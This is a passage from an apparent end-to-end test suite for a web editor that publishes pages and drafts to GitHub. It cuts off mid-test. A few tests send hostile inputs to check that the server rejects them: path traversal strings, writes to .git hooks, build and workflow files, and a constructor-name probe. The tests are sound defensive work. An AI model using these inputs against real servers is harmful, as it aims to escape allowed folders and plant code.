    await page.getByRole('dialog').waitFor({ state: 'detached' });
    assert.deepEqual(github.history()[0].files, [STARTER]);
    assert.match(String(github.read(STARTER)), /title: Starter care\ndescription: Flour, water and a lot of patience/);
    assert.match(String(github.read(LOAF)), /Theirs/);
    // The page that is open shows what was combined.
    assert.match(await page.getByLabel('Description *').inputValue(), /a lot of patience/);
    await button.click();
    await dialog.getByRole('button', { name: 'Publish 1 page' }).click();
    await dialog.getByRole('button', { name: 'Open the page' }).click();
    await page.getByRole('button', { name: 'Publish…' }).waitFor();
    assert.equal(await page.getByLabel('Title *').inputValue(), 'Mine');
  },

  async 'publish several: saved drafts are listed, not chosen'(t) {
    const { page, github } = t;
    await openLoaf(t);
    await page.getByLabel('Title *').fill('From a draft');
    await saveDraft(t);
    await page.getByRole('button', { name: 'Pages', exact: true }).click();
    await page.getByRole('button', { name: 'New page' }).click();
    await page.getByLabel('What is it called?').fill('Winter menu');
    await page.getByRole('dialog').getByRole('button', { name: 'Start writing' }).click();
    await append(t, 'Soup.');
    await saveDraft(t);
    await page.getByRole('button', { name: 'Pages', exact: true }).click();
    await page.reload();
    await page.getByRole('region', { name: 'Your site online' }).getByRole('button', { name: 'Review and publish' }).click();
    const dialog = page.getByRole('dialog', { name: 'Publish changes' });
    assert.equal(await dialog.getByRole('button', { name: 'Publish 0 pages' }).isDisabled(), true);
    await dialog.getByRole('checkbox', { name: /Winter menu/ }).check();
    assert.equal(await dialog.getByLabel('Describe the change').inputValue(), 'Add “Winter menu”');
    await dialog.getByText('Still empty, but required: Description').waitFor();
    await dialog.getByRole('checkbox', { name: /From a draft/ }).check();
    await dialog.getByRole('button', { name: 'Publish 2 pages' }).click();
    await page.getByRole('status').filter({ hasText: 'Published 2 pages' }).waitFor();
    assert.deepEqual(github.history()[0].files.sort(), [LOAF, 'content/journal/winter-menu.md']);
    assert.match(String(github.read('content/journal/winter-menu.md')), /Soup\./);
    assert.deepEqual(github.drafts(), []);
    assert.equal(await page.getByText('Unpublished changes', { exact: true }).count(), 0);
  },

  async 'publish several: over two repositories, a conflict in one stops both'(t) {
    const { page, github } = t;
    const content = github.others['bakery-content'];
    github.push('.gitmodules', '[submodule "shared"]\n\tpath = shared\n\turl = https://github.com/demo/bakery-content.git\n');
    github.addSubmodule('shared', content.head());
    github.push('frontmatter.json', '{ "frontMatter.content.pageFolders": [{ "title": "News", "path": "[[workspace]]/shared/posts" }, { "title": "Journal", "path": "[[workspace]]/content/journal" }] }');
    await page.reload();
    await page.getByRole('button', { name: /A second oven/ }).click();
    await append(t, ' At last.');
    await page.getByRole('button', { name: 'Pages', exact: true }).click();
    await page.getByRole('button', { name: /Keeping a starter/ }).click();
    await append(t, ' Yes.');
    const before = [github.history().length, content.history().length];
    github.push('content/journal/keeping-a-starter.md', files['content/journal/keeping-a-starter.md'].replace('five weeks', 'six weeks'));
    const button = page.getByRole('region', { name: 'Your site online' }).getByRole('button', { name: 'Review and publish' });
    const dialog = page.getByRole('dialog', { name: 'Publish changes' });
    await button.click();
    await dialog.getByRole('button', { name: 'Publish 2 pages' }).click();
    await dialog.getByText('Someone else also changed the text').waitFor();
    assert.deepEqual([github.history().length, content.history().length], [before[0] + 1, before[1]]);
    await dialog.getByRole('button', { name: 'Publish 1 page' }).click();
    await dialog.waitFor({ state: 'detached' });
    assert.match(String(content.read('posts/oven.md')), /May\. At last\./);
    assert.equal(github.pointer('shared'), content.head());
  },

  async 'a sign-in that fails says why'(t) {
    const { page, github, url } = t;
    const message = (text) => page.getByRole('alert').filter({ hasText: text }).waitFor();
    await page.getByRole('button', { name: 'Sign out' }).click();
    await page.getByRole('link', { name: 'Sign in with GitHub' }).waitFor();
    github.refuse = 'incorrect_client_credentials';
    await page.getByRole('link', { name: 'Sign in with GitHub' }).click();
    await message('client ID and client secret don’t belong together');
    github.refuse = 'bad_verification_code';
    await page.getByRole('link', { name: 'Sign in with GitHub' }).click();
    await message('GitHub didn’t complete the sign-in');
    github.refuse = null;
    await page.goto(`${url}/api/auth/callback?code=x&state=made-up`);
    await message('This sign-in took too long');
    await page.goto(`${url}/api/auth/callback?error=access_denied&state=x`);
    await message('You cancelled');
    await page.goto(`${url}/?error=constructor`);
    assert.equal(await page.getByRole('alert').count(), 0);
    // From installing the app: that code is not used, but a normal sign-in follows.
    await page.goto(`${url}/api/auth/callback?code=from-elsewhere&installation_id=1&setup_action=install`);
    await page.getByRole('button', { name: /my-site/ }).waitFor();
  },

  async 'the header stays at the top'(t) {
    const { page } = t;
    const box = async (selector) => page.locator(selector).evaluate((e) => { const { top, bottom } = e.getBoundingClientRect(); return [Math.round(top), Math.round(bottom)]; });
    const scroll = async () => {
      await page.evaluate(() => scrollTo(0, 400));
      await page.waitForFunction(() => scrollY > 100);
    };
    await page.setViewportSize({ width: 1360, height: 500 });
    await openLoaf(t);
    await scroll();
    const [top, bottom] = await box('.header');
    assert.equal(top, 0);
    // The title and buttons of the page come right below it.
    assert.equal((await box('.editor-head'))[0], bottom);
    // The toolbar of the text stays right below that.
    const frame = async () => {
      const [head, bar] = [await box('.editor-head'), await box('.markdown-head')];
      return { under: head[1] - bar[0] };
    };
    await page.evaluate(() => scrollTo(0, 0));
    const atRest = await frame();
    await page.evaluate(() => scrollTo(0, 150));
    assert.equal(await page.evaluate(() => scrollY), 150);
    const pinned = await frame();
    assert.ok(Math.abs(pinned.under) <= 1 && Math.abs(atRest.under) <= 1, JSON.stringify({ atRest, pinned }));
    await page.screenshot({ path: `${OUT}header.png` });
    // The fields next to the text scroll on their own: neither one moves the other.
    const fields = page.locator('.side-body:visible');
    const side = await box('.panes > .fields');
    assert.ok(side[1] <= 500, 'the panel fits in the window');
    await fields.hover();
    await page.mouse.wheel(0, 300);
    await page.waitForFunction(() => document.querySelector('.side-body:not([hidden])').scrollTop > 100);
    assert.equal(await page.evaluate(() => scrollY), 150);
    assert.deepEqual(await box('.panes > .fields'), side);
    // Also at the very end of the page.
    await page.evaluate(() => scrollTo(0, document.documentElement.scrollHeight));
    await page.waitForFunction(() => scrollY > 150 && innerHeight + scrollY >= document.documentElement.scrollHeight - 1);
    assert.deepEqual(await box('.panes > .fields'), side);
    const inner = await fields.evaluate((e) => e.scrollTop);
    await page.evaluate(() => scrollTo(0, 0));
    assert.equal(await fields.evaluate((e) => e.scrollTop), inner);
    // On a phone only the header stays, with the button to publish in it.
    await page.setViewportSize({ width: 390, height: 844 });
    await page.getByLabel('Title *').fill('Small');
    await scroll();
    assert.equal((await box('.topbar'))[0], 0);
    await page.screenshot({ path: `${OUT}header-phone.png` });
    assert.equal(await page.evaluate(() => document.documentElement.scrollWidth - innerWidth) <= 0, true);
    await page.getByRole('button', { name: 'Publish 1 change' }).click();
    await page.getByRole('dialog', { name: 'Publish changes' }).getByRole('button', { name: 'Publish 1 page' }).click();
    await page.getByRole('dialog').waitFor({ state: 'detached' });
    assert.match(String(t.github.read(LOAF)), /title: "?Small/);
  },

  async 'draft: GitHub denies branch creation, retry after permission approval'(t) {
    const { page, github } = t;
    await openLoaf(t);
    await page.getByLabel('Title *').fill('Still editing');
    github.denyCreateRef = true;
    await page.getByRole('button', { name: 'Save draft' }).click();
    await page.getByText(`GitHub denied POST git/refs on ${github.owner}/${github.repo}.`).waitFor();
    await page.getByText(/Contents: Read and write/).waitFor();
    assert.deepEqual(github.drafts(), []);
    assert.equal(await page.getByLabel('Title *').inputValue(), 'Still editing');
    github.denyCreateRef = false;
    await saveDraft(t);
  },

  async 'draft: save, go on after a reload, publish'(t) {
    const { page, github } = t;
    await openLoaf(t);
    await page.getByLabel('Title *').fill('Not yet');
    await append(t, '\n\n');
    await paste(t, ['later.png']);
    await page.getByRole('button', { name: 'Insert', exact: true }).click();
    await saveDraft(t);
    assert.equal(github.history().length, 1, 'nothing is published');
    assert.equal(github.drafts().length, 1);
    assert.match(github.drafts()[0], /^frontmatter-drafts\/country-loaf-/);
    assert.match(github.draftCommit().message, /^Draft of “Not yet” \[skip ci\]\n/);
    assert.deepEqual(github.draft('public/images/later.png'), PNG);
    // The other lines are untouched, also the date of the last change: that is for publishing.
    assert.deepEqual(lines(files[LOAF], github.draft(LOAF)), { gone: ['title: "Our country loaf, step by step"'], added: ['title: "Not yet"', '![](/images/later.png)', '**'] });
    assert.equal(await page.getByRole('button', { name: 'Save draft' }).isDisabled(), true);
    await page.screenshot({ path: `${OUT}draft.png` });

    // No warning on leaving: it is safe on GitHub.
    await reopen(t);
    assert.equal(await page.getByLabel('Title *').inputValue(), 'Not yet');
    await page.getByRole('status').filter({ hasText: 'Draft, not published yet' }).waitFor();
    await page.getByRole('button', { name: 'Pages', exact: true }).click();
    await status(t, /^Not online yet 1$/);
    await page.locator('.pages li', { hasText: 'Unpublished changes' }).waitFor();
    assert.equal(await page.locator('.pages li').count(), 1);
    await page.screenshot({ path: `${OUT}draft-list.png` });
    await openLoaf(t);
    await page.getByLabel('Title *').fill('Almost');
    page.once('dialog', (d) => d.accept());
    await more(t, /^(Discard|Throw away)/);
    await page.waitForFunction(() => document.querySelector('h1')?.textContent === 'Not yet');
    await page.getByLabel('Title *').fill('Now');
    await saveDraft(t);
    assert.equal(github.draftCommit().parents.length, 2, 'builds on the first draft');

    await page.getByRole('button', { name: 'Publish…' }).click();
    await page.screenshot({ path: `${OUT}publish.png` });
    await page.getByRole('button', { name: 'Publish to main' }).click();
    await saved(t);
    assert.deepEqual(github.history()[0].files.sort(), [LOAF, 'public/images/later.png']);
    assert.match(String(github.read(LOAF)), /title: "Now"/);
    assert.match(String(github.read(LOAF)), new RegExp(`lastmod: ${today()}`));
    assert.deepEqual(github.drafts(), []);
    await reopen(t);
    assert.equal(await page.getByRole('button', { name: 'Delete draft' }).count(), 0);
  },

  async 'draft: a new page, only listed as a draft until it is published'(t) {
    const { page, github } = t;
    await page.getByRole('button', { name: 'New page' }).click();
    await page.getByLabel('What is it called?').fill('Winter menu');
    await page.getByRole('dialog').getByRole('button', { name: 'Start writing' }).click();
    await append(t, 'Soup.');
    await saveDraft(t);
    await page.getByRole('button', { name: 'Pages', exact: true }).click();
    await page.reload();
    await page.locator('.pages li', { hasText: 'Winter menu' }).getByText('Unpublished changes').waitFor();
    await page.getByRole('button', { name: /Winter menu/ }).click();
    await page.locator('.cm-content').getByText('Soup.').waitFor();
    await append(t, ' And bread.');
    await save(t);
    await saved(t);
    assert.equal(github.history()[0].message, 'Add “Winter menu”');
    assert.match(String(github.read('content/journal/winter-menu.md')), /Soup\. And bread\./);
    assert.deepEqual(github.drafts(), []);
    // And one that never gets there.
    await page.getByRole('button', { name: 'Pages', exact: true }).click();
    await page.getByRole('button', { name: 'New page' }).click();
    await page.getByLabel('What is it called?').fill('Never mind');
    await page.getByRole('dialog').getByRole('button', { name: 'Start writing' }).click();
    await saveDraft(t);
    await more(t, /^Delete draft/);
    await page.getByRole('dialog').getByRole('button', { name: 'Delete draft' }).click();
    await page.getByRole('heading', { name: 'Pages', level: 1 }).waitFor();
    assert.equal(await page.getByRole('button', { name: /Never mind/ }).count(), 0);
    assert.deepEqual(github.drafts(), []);
  },

  async 'draft: the published page changed meanwhile, both survive'(t) {
    const { page, github } = t;
    await openLoaf(t);
    await page.getByLabel('Title *').fill('Mine');
    await saveDraft(t);
    github.push(LOAF, files[LOAF].replace('minutes: 45', 'minutes: 60'));
    await reopen(t);
    assert.equal(await page.getByLabel('Title *').inputValue(), 'Mine');
    await append(t, ' More.');
    await page.getByRole('button', { name: 'Save draft' }).click();
    await page.getByRole('status').filter({ hasText: 'Draft saved, together with changes' }).waitFor();
    assert.match(String(github.draft(LOAF)), /minutes: 60/);
    github.push(LOAF, files[LOAF].replace('Our country loaf, step by step', 'Theirs'));
    await save(t);
    await page.getByText('Someone else also changed “Title”').waitFor();
    await page.getByRole('button', { name: 'Use theirs' }).click();
    // Back to what is published: saving that clears the draft.
    await page.getByRole('button', { name: 'Save draft' }).click();
    await page.getByRole('status').filter({ hasText: 'the draft is removed' }).waitFor();
    assert.deepEqual(github.drafts(), []);
    assert.equal(github.history().length, 3);
  },

  async 'draft: someone saved a newer one, you choose'(t) {
    const { page, github, context } = t;
    await openLoaf(t);
    const other = onlySeen(await context.newPage());
    await other.goto(page.url());
    await other.getByLabel('Title *').fill('From the other tab');
    await saveDraft({ page: other });
    await page.getByLabel('Title *').fill('Mine');
    const button = page.getByRole('button', { name: 'Save draft' });
    await button.click();
    await page.getByText('A newer draft of this page was saved').waitFor();
    assert.match(String(github.draft(LOAF)), /From the other tab/);
    await page.getByRole('button', { name: 'Open the newer draft' }).click();
    await page.waitForFunction(() => document.querySelector('h1')?.textContent === 'From the other tab');
    await page.getByLabel('Title *').fill('Mine after all');
    await saveDraft(t);
    // The other tab is behind now, and keeps its own.
    await other.getByLabel('Title *').fill('Again');
    await other.getByRole('button', { name: 'Save draft' }).click();
    await other.getByRole('button', { name: 'Keep mine' }).click();
    await saveDraft({ page: other });
    assert.match(String(github.draft(LOAF)), /title: "Again"/);
    // Publishing never throws away a newer draft.
    await page.getByLabel('Title *').fill('Out');
    await save(t);
    await page.getByRole('status').filter({ hasText: 'Someone else saved a newer draft' }).waitFor();
    assert.match(String(github.read(LOAF)), /title: "Out"/);
    assert.match(String(github.draft(LOAF)), /title: "Again"/);
  },

  async 'draft: in a submodule, and after a commit from elsewhere'(t) {
    const { page, github } = t;
    const content = github.others['bakery-content'];
    github.push('.gitmodules', '[submodule "shared"]\n\tpath = shared\n\turl = https://github.com/demo/bakery-content.git\n');
    github.addSubmodule('shared', content.head());
    github.push('frontmatter.json', '{ "frontMatter.content.pageFolders": [{ "title": "News", "path": "[[workspace]]/shared/posts" }] }');
    await page.reload();
    await page.getByRole('button', { name: /A second oven/ }).click();
    await append(t, ' At last.');
    await saveDraft(t);
    assert.deepEqual(github.drafts(), []);
    assert.equal(content.history().length, 1);
    content.pushDraft('posts/oven.md', String(content.draft('posts/oven.md')).replace('At last.', 'Finally.'), 'Fix wording');
    await page.reload();
    await page.locator('.cm-content').getByText('Finally.').waitFor();
    await append(t, ' Really.');
    await saveDraft(t);
    await save(t);
    await saved(t);
    assert.match(String(content.read('posts/oven.md')), /May\. Finally\. Really\./);
    assert.deepEqual(content.drafts(), []);
    assert.equal(github.pointer('shared'), content.head());
  },

  async 'draft: deleting the page takes its draft along, and the server checks what it gets'(t) {
    const { page, github } = t;
    const call = (method, body) => page.evaluate(([m, b]) => fetch('/api/draft', { method: m, headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(b) }).then((r) => r.status), [method, body]);
    const base = { owner: 'demo', repo: 'my-site', branch: 'main', title: 'x' };
    for (const file of [{ path: 'package.json', content: '{}' }, { path: '.github/workflows/deploy.md', content: 'x' }, { path: 'public/a.png', base64: '' }]) {
      assert.equal(await call('POST', { ...base, files: [{ baseSha: null, ...file }] }), 400, file.path);
    }
    assert.equal(await call('POST', { ...base, files: [{ path: 'content/a.md', baseSha: null, content: 'x' }, { path: 'build.js', baseSha: null, base64: '' }] }), 400);
    assert.equal(await call('DELETE', { ...base, path: LOAF, known: 'main' }), 400);
    assert.deepEqual(github.drafts(), []);
    await openLoaf(t);
    await page.getByLabel('Title *').fill('Mine');
    await saveDraft(t);
    await more(t, /^Delete page/);
    await page.getByRole('button', { name: 'Delete from main' }).click();
    await page.getByRole('heading', { name: 'Pages', level: 1 }).waitFor();
    assert.deepEqual(github.drafts(), []);
    assert.equal(await page.locator('.pages li').count(), 4);
  },

  async 'many posts: pages, and going back to the same place'(t) {
    const { page } = t;
    await openBig(t);
    assert.deepEqual(await titles(t), posts(130, 107));
    await page.screenshot({ path: `${OUT}dashboard.png` });
    // Files are only renamed, moved and deleted from the list in the desktop app.
    await page.getByRole('button', { name: 'Actions', exact: true }).first().click();
    const actions = page.locator('.page-menu');
    await actions.getByRole('button', { name: 'Open', exact: true }).waitFor();
    assert.equal(await actions.getByRole('button', { name: /Rename|Move|Delete|Pin/ }).count(), 0);
    await page.keyboard.press('Escape');
    await actions.waitFor({ state: 'detached' });
    const pager = page.getByRole('navigation', { name: 'Pages of the list' });
    await pager.getByText('1–24 of 130').waitFor();
    assert.equal(await pager.getByRole('button', { name: 'Previous page' }).isDisabled(), true);
    await pager.getByRole('button', { name: 'Next page' }).click();
    await pager.getByText('25–48 of 130').waitFor();
    assert.deepEqual(await titles(t), posts(106, 83));
    await pager.getByRole('button', { name: 'Page 6' }).click();
    await pager.getByText('121–130 of 130').waitFor();
    assert.equal(await pager.getByRole('button', { name: 'Next page' }).isDisabled(), true);
    // Each page is a step to go back from.
    await page.goBack();
    await pager.getByText('25–48 of 130').waitFor();

    // A search starts at the first page, and survives opening a post and reloading.
    await page.getByLabel('Search pages').pressSequentially('number even');
    await pager.getByText('1–24 of 65').waitFor();
    await filters(t);
    await page.getByLabel('Folder').selectOption('Blog');
    await pager.getByRole('button', { name: 'Page 2' }).click();
    const [there, address] = [await titles(t), page.url()];
    assert.deepEqual([...new URL(address).searchParams].sort(), [['folder', 'Blog'], ['page', '2'], ['q', 'number even'], ['repo', 'demo/big-site'], ['view', 'content']]);
    await page.locator('.pages li > button').nth(3).click();
    await page.getByLabel('Title', { exact: true }).waitFor();
    await page.getByRole('button', { name: 'Pages', exact: true }).click();
    assert.deepEqual(await titles(t), there);
    assert.equal(page.url(), address);
    await page.reload();
    await page.locator('.pages li').first().waitFor();
    assert.deepEqual(await titles(t), there);
    assert.equal(await page.getByLabel('Search pages').inputValue(), 'number even');

    // The screen starts over, and the post that was open is on the home screen.
    await tab(t, 'Pages');
    assert.deepEqual(await titles(t), posts(130, 107));
    await tab(t, 'Home');
    assert.match(await page.getByRole('list', { name: 'Pages to go on with' }).getByRole('button').first().innerText(), new RegExp(there[3]));

    // A page number that no longer exists is the last one.
    await page.goto(`${t.url}/app?repo=demo/big-site&page=99`);
    await pager.getByText('121–130 of 130').waitFor();
    await filters(t);
    await page.getByLabel('Sort', { exact: true }).selectOption('oldest');
    await pager.getByText('1–24 of 130').waitFor();
    assert.equal((await titles(t))[0], 'Post number 1');
  },

  async 'many posts: drafts, scheduled posts and unpublished changes'(t) {
    const { page } = t;
    await openBig(t);
    const group = page.getByRole('group', { name: 'Status' });
    assert.deepEqual(await group.getByRole('button').allInnerTexts(), ['All 130', 'Published 125', 'Drafts 3', 'Scheduled 2']);
    await status(t, 'Scheduled');
    assert.deepEqual(await titles(t), ['Post number 130', 'Post number 129']);
    await status(t, 'Drafts');
    assert.deepEqual(await titles(t), ['Post number 100', 'Post number 50', 'Post number 5']);
    // The counts follow the other filters.
    await filters(t);
    await page.getByLabel('Tag', { exact: true }).selectOption('odd');
    assert.deepEqual(await group.getByRole('button').allInnerTexts(), ['All 65', 'Published 63', 'Drafts 1', 'Scheduled 1']);
    await page.getByRole('button', { name: /Post number 5\b/ }).click();
    await page.getByLabel('Title', { exact: true }).fill('Changed');
    await page.getByRole('button', { name: 'Pages', exact: true }).click();
    await status(t, 'Not online yet 1');
    assert.deepEqual(await titles(t), ['Post number 5']);
  },

  async 'a site shows right away on the next visit, and only what changed is read'(t) {
    const { page, github } = t;
    const big = github.others['big-site'];
    await openBig(t);
    await checked(t);
    assert.ok(github.texts.length >= 130);
    await page.waitForTimeout(300);

    big.push('content/blog/post-128.md', bigSite['content/blog/post-128.md'].replace('Post number 128', 'Renamed elsewhere'));
    github.texts.length = 0;
    let go;
    github.hold = new Promise((resolve) => (go = resolve));
    await page.reload();
    // GitHub hasn't answered yet.
    await page.getByText('Checking for changes…').waitFor();
    assert.equal((await titles(t))[2], 'Post number 128');
    go();
    await page.locator('.pages .page-title').getByText('Renamed elsewhere').waitFor();
    await checked(t);
    // The settings, and the one page.
    assert.equal(github.texts.length, 2);
    assert.equal((await titles(t)).length, 24);

    // A post opened before the answer has the draft that was saved elsewhere.
    github.hold = new Promise((resolve) => (go = resolve));
    await page.reload();
    await page.getByRole('button', { name: /Post number 127/ }).click();
    await page.getByLabel('Title', { exact: true }).fill('x').catch(() => {});
    go();
    await page.getByLabel('Title', { exact: true }).fill('Typed early');
    await checked(t);
    assert.equal(await page.getByLabel('Title', { exact: true }).inputValue(), 'Typed early');
    await page.getByText('Saved on this device').waitFor();
    page.once('dialog', (d) => d.accept());

    // GitHub is away: the site stays, and says how old it is.
    t.expected = /status of 5/;
    await page.route('**/api/site', (r) => r.fulfill({ status: 502, json: { error: 'GitHub is having problems.' } }));
    await page.goto(`${t.url}/app?repo=demo/big-site&view=content`);
    await page.getByRole('alert').filter({ hasText: 'as this browser last saw it. GitHub is having problems.' }).waitFor();
    assert.equal((await titles(t)).length, 24);
    await page.unroute('**/api/site');
    await page.getByRole('button', { name: 'Try again' }).click();
    await page.getByRole('alert').waitFor({ state: 'detached' });

    // Signing out takes it along.
    const kept = () => page.evaluate(() => new Promise((resolve) => {
      const open = indexedDB.open('frontmatter');
      open.onsuccess = () => {
        const tx = open.result.transaction(['sites', 'copies']);
        const count = tx.objectStore('sites').count();
        const copies = tx.objectStore('copies').count();
        tx.oncomplete = () => (open.result.close(), resolve([count.result, copies.result, Object.keys(localStorage).filter((k) => k.startsWith('recent:')).length]));
      };
    }));
    assert.deepEqual(await kept(), [2, 1, 1]);
    page.once('dialog', (d) => d.accept());
    await page.getByRole('button', { name: 'Sign out' }).click();
    await page.getByRole('link', { name: 'Sign in with GitHub' }).waitFor();
    assert.deepEqual(await kept(), [0, 0, 0]);
  },

  async 'a site that can no longer be opened is not shown from memory'(t) {
    const { page } = t;
    await openBig(t);
    await page.waitForTimeout(300);
    await page.route('**/api/site', (r) => r.fulfill({ status: 404, json: { error: 'GitHub could not find this.' } }));
    await page.reload();
    await page.getByRole('heading', { name: 'This site can’t be opened' }).waitFor();
    assert.equal(await page.locator('.pages li').count(), 0);
    await page.unroute('**/api/site');
    let go;
    t.github.hold = new Promise((resolve) => (go = resolve));
    await page.reload();
    await page.getByText('Loading demo/big-site…').waitFor();
    await page.waitForTimeout(300);
    assert.equal(await page.locator('.pages li').count(), 0);
    go();
    await page.locator('.pages li').first().waitFor();
  },

  async 'lists show small versions of photos'(t) {
    const { page } = t;
    await openBig(t);
    const original = bigSite['public/photo.png'].length;
    const image = page.locator('.cards img');
    assert.equal(await image.evaluate((i) => i.decode().then(() => i.naturalWidth)), 640);
    const small = await page.request.get(new URL(await image.getAttribute('src'), t.url).href);
    assert.equal(small.headers()['content-type'], 'image/webp');
    assert.ok((await small.body()).length < original / 10, `${(await small.body()).length} of ${original}`);
    assert.match(small.headers()['cache-control'], /private, max-age=31536000/);
    await tab(t, 'Media');
    assert.equal(await page.locator('.grid img').evaluate((i) => i.decode().then(() => i.naturalWidth)), 640);
    // Opened, it is the real one.
    await page.locator('.grid button').click();
    await page.getByText('1000 × 600').waitFor();
  },

  async 'taxonomy: counts, and the pages behind a tag'(t) {
    const { page } = t;
    await tab(t, 'Tags');
    await page.screenshot({ path: `${OUT}taxonomy.png` });
    assert.match(await page.locator('.terms li').first().innerText(), /sourdough\s+2 pages/);
    // Changing the lists is for the app on a computer.
    assert.equal(await page.getByRole('button', { name: /^Add |Your own kind/ }).count(), 0);
    await page.getByRole('button', { name: /^starter/ }).click();
    await page.getByRole('heading', { name: 'Pages', level: 1 }).waitFor();
    assert.equal(await page.locator('.pages li').count(), 1);
    await filters(t);
    await page.getByLabel('Tag', { exact: true }).selectOption('');
    await status(t, /^Drafts 1$/);
    assert.equal(await page.locator('.pages li').count(), 1);
    await page.locator('.pages li').getByText('We open earlier this summer').waitFor();
  },

  async 'insights: posts per year, and what was published in one'(t) {
    const { page, github } = t;
    github.push('content/journal/first.md', '---\ntitle: The first\ndate: 2023-12-31\ntags: [shop]\n---\n\nHi.');
    github.push('content/journal/later.md', '---\ntitle: Later\ndate: 2999-01-01\n---\n\nNot yet.');
    await page.reload();
    await checked(t);
    await tab(t, 'Insights');
    // It opens with the last year, in a sentence.
    await page.getByText(/^You published 2 posts in 2026, 2 more than in 2025\./).waitFor();
    await page.getByRole('navigation', { name: 'Years' }).getByRole('button', { name: /^All years/ }).click();
    const years = page.getByRole('region', { name: 'Posts per year' });
    await years.getByRole('button', { name: '2023: 1 post' }).waitFor();
    // A quiet year is there too.
    await years.getByRole('button', { name: '2024: 0 posts' }).waitFor();
    assert.match(await page.locator('.figures').innerText(), /Drafts\s+1\s+1 scheduled/);
    await page.screenshot({ path: `${OUT}insights.png` });
    await page.setViewportSize({ width: 390, height: 844 });
    assert.ok(await page.evaluate(() => [...document.querySelectorAll('.bars li')].every((li) => li.getBoundingClientRect().right <= li.closest('.panel').getBoundingClientRect().right)), 'the chart fits on a phone');
    await page.setViewportSize({ width: 1360, height: 860 });
    await years.getByRole('button', { name: '2026: 2 posts' }).click();
    await page.getByRole('heading', { name: '2026', exact: true }).waitFor();
    assert.match(await page.locator('.figures').innerText(), /2 more than in 2025/);
    await page.screenshot({ path: `${OUT}insights-year.png`, fullPage: true });
    await page.getByRole('button', { name: 'Previous year' }).click();
    await page.getByText('Nothing was published in 2025.').waitFor();
    await page.keyboard.press('ArrowRight');
    await page.getByRole('region', { name: 'Published in 2026' }).getByRole('button', { name: /Our country loaf/ }).click();
    await page.getByLabel('Title *').waitFor();
    // Back is the year again.
    await page.goBack();
    await page.getByRole('heading', { name: '2026', exact: true }).waitFor();
  },

  async 'the server keeps workspaces and other files out of reach'(t) {
    const { page, github } = t;
    const call = (url, body) => page.evaluate(([u, b]) => fetch(u, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(b) }).then(async (r) => [r.status, (await r.json()).error ?? '']), [url, body]);
    const base = { owner: 'demo', repo: 'my-site', branch: 'main' };
    assert.equal((await call('/api/commit', { ...base, message: 'x', files: [{ path: 'package.json', baseSha: null, content: '{}' }] }))[0], 400);
    assert.equal((await call('/api/commit', { ...base, message: 'x', files: [{ path: 'data/other.json', baseSha: null, content: '{}' }] }))[0], 400);
    assert.equal(github.history().length, 1);
    await start(t);
    for (const path of ['../../outside.txt', '.git/config', 'a/../../x', 'a/../.GIT/hooks/x']) {
      assert.notEqual((await call('/api/workspace/files', { ...base, files: [{ path, content: 'x' }] }))[0], 200, path);
    }
    // Someone else's session gets a workspace of its own.
    const other = await fetch(`${t.url}/api/workspace/status?owner=demo&repo=my-site&branch=main`);
    assert.equal(other.status, 401);
    // The runner itself answers nobody without its key.
    assert.ok([401, 403].includes((await fetch(`${t.runner}/w/${'a'.repeat(24)}/status`)).status));
  },

  async 'first start: create the GitHub App, then sign in with it'(t) {
    const { page, github } = t;
    const file = join(folder, 'first-start.vars');
    // While the page waits for the editor to start, and after it stopped.
    t.expected = /ERR_CONNECTION_REFUSED/;
    const api = vars.GITHUB_API_URL;
    writeFileSync(file, `# Mine\nGITHUB_API_URL=${api}\nGITHUB_WEB_URL=${api}\nGITHUB_CLIENT_ID=\n`);
    const port = 20000 + Math.floor(Math.random() * 20000);
    const dev = spawn(process.execPath, ['scripts/dev.mjs'], { env: { ...process.env, FM_VARS_FILE: file, PORT: String(port) } });
    let output = '';
    [dev.stdout, dev.stderr].forEach((s) => s.on('data', (d) => (output += d)));
    try {
      const url = `http://localhost:${port}`;
      while (!output.includes(url)) {
        assert.equal(dev.exitCode, null, output);
        await new Promise((r) => setTimeout(r, 50));
      }
      assert.equal((await fetch(`${url}/created?code=code_x_app&state=guessed`)).status, 400);
      await page.goto(url);
      await page.screenshot({ path: `${OUT}setup.png` });
      await page.getByLabel('Organization').fill('bakery-org');
      await page.getByRole('button', { name: 'Continue on GitHub' }).click();
      await page.getByRole('link', { name: 'Sign in with GitHub' }).waitFor({ timeout: 30000 });
      const { manifest } = github;
      assert.equal(manifest.from, '/organizations/bakery-org/settings/apps/new');
      assert.deepEqual(manifest.default_permissions, { contents: 'write', metadata: 'read' });
      assert.equal(manifest.public, false);
      const kept = readFileSync(file, 'utf8');
      assert.match(kept, /^# Mine\n[^]*GITHUB_CLIENT_ID=Iv1\.made\nGITHUB_CLIENT_SECRET=made-secret\nGITHUB_APP_SLUG=made-here\n$/);
      assert.ok(!kept.includes('PRIVATE'));
      assert.equal(statSync(file).mode & 0o077, 0, 'only readable by its owner');
      assert.ok(!output.includes('made-secret'));
      // GitHub only accepts the address the app was registered with.
      const login = await fetch(`${url}/api/auth/login`, { redirect: 'manual' });
      assert.ok(manifest.callback_urls.includes(new URL(login.headers.get('location')).searchParams.get('redirect_uri')));
      await page.getByRole('link', { name: 'Sign in with GitHub' }).click();
      await page.getByRole('button', { name: /my-site/ }).waitFor();
      assert.match(await page.getByRole('link', { name: 'Add another repository' }).getAttribute('href'), /\/apps\/made-here\/installations\/new$/);
    } finally {
      dev.kill('SIGINT');
      await new Promise((r) => (dev.exitCode === null ? dev.once('exit', r) : r()));
    }
  },

  async 'only people on the list get in'(t) {
    const { page, github, context } = t;
    const status = () => page.evaluate(() => fetch('/api/repos').then((r) => r.status));
    const cookie = (await context.cookies()).filter((c) => c.name === 'fm_session').map((c) => `fm_session=${c.value}`)[0];
    // The login now belongs to someone else: noticed when the token is renewed.
    github.login = 'stranger';
    github.expireTokens();
    await page.reload();
    await page.getByRole('alert').waitFor();
    assert.equal(await status(), 401);
    await page.goto(t.url);
    await page.getByRole('link', { name: 'Sign in with GitHub' }).click();
    await page.getByRole('alert').getByText('not on the list of people').waitFor();
    await page.screenshot({ path: `${OUT}no-access.png` });
    assert.equal(await status(), 401);
    github.login = 'Someone-Else';
    await page.getByRole('link', { name: 'Sign in with GitHub' }).click();
    await page.getByRole('button', { name: /my-site/ }).waitFor();

    // The same app online, before a list is set: closed, also for a session that was fine.
    const { ALLOWED_USERS: _, ...open } = vars;
    const online = await startApp({ vars: { ...open, RUNNER_URL: '' }, folder: join(folder, 'online') });
    try {
